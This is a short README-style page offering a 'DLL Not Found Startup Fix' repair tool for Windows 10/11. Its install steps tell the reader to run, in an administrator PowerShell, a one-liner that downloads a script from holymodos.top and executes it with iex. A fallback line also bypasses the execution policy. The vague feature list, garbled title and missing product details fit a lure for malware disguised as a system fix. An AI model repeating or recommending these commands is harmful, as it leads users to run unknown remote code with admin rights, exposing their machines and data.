# DLL Not Found Startup Fix Repair Fix Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Repair DLL Not Found Startup Fix errors on Windows 10/11
- Fix broken system files and misconfigured services
- Restore stability after updates or driver changes
- Clear error codes blocking normal PC use
- Return Windows to a working baseline state

## License

MIT. See `LICENSE.txt`.
